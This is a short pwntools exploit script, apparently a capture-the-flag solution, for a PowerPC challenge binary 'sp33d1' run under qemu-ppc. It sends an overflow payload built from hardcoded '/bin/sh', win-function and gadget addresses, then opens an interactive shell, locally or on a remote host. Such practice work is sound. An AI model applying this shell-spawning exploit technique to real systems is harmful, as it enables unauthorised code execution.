from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = ["/usr/bin/qemu-ppc", "./sp33d1"]
context.binary = exe = ELF(_path[1], checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(["qemu-ppc",  "./sp33d1"])

def p(_data, _arch = 32, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    _bin_sh = 0x10077A8C
    _win = 0x100005F8
    gadget = 0x100514b0
    payload = p(_bin_sh) * (0x18 >> 3) + p(_bin_sh) * 4 + p(gadget) + (p(_win) + p(_bin_sh)) * 0x10
    sla(b'pwn: ', payload)
    check()

if __name__ == "__main__":
    main()
